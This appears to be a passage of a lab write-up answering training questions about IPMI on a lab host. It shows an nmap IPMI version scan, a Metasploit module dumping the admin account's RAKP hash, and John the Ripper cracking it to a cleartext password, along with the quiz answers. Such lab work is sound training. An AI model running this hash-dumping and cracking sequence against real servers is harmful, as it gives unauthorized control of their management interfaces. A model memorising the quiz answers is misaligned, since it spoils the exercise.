
```shell
sudo nmap -sU --script ipmi-version -p 623 10.129.161.218
Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-08-07 00:58 CDT
Nmap scan report for 10.129.161.218
Host is up (0.0022s latency).

PORT    STATE SERVICE
623/udp open  asf-rmcp
| ipmi-version: 
|   Version: 
|     IPMI-2.0
|   UserAuth: password, md5, md2, null
|   PassAuth: auth_msg, auth_user, non_null_user
|_  Level: 1.5, 2.0

Nmap done: 1 IP address (1 host up) scanned in 0.29 seconds
```

### `What username is configured for accessing the host via IPMI?`

```shell
[msf](Jobs:0 Agents:0) auxiliary(scanner/ipmi/ipmi_dumphashes) >> set OUTPUT_JOHN_FILE out.john
[msf](Jobs:0 Agents:0) auxiliary(scanner/ipmi/ipmi_dumphashes) >> run
[+] 10.129.161.218:623 - IPMI - Hash found: admin:a270f6f682000000f6eee25ffc397b9e27e9087a18ace54340c783233ef350a5fd8e7f6601e3c9f6a123456789abcdefa123456789abcdef140561646d696e:03988ec9f37629da9b3e28aa6321ff3048e580d3

```


### `What is the account's cleartext password?`

`trinity`

```shell
john --fork=8 --incremental:alpha --format=rakp ./out.john
Using default input encoding: UTF-8
Loaded 1 password hash (RAKP, IPMI 2.0 RAKP (RMCP+) [HMAC-SHA1 256/256 AVX2 8x])
Node numbers 1-8 of 8 (fork)
Press 'q' or Ctrl-C to abort, almost any other key for status
trinity          (10.129.161.218 admin) 
```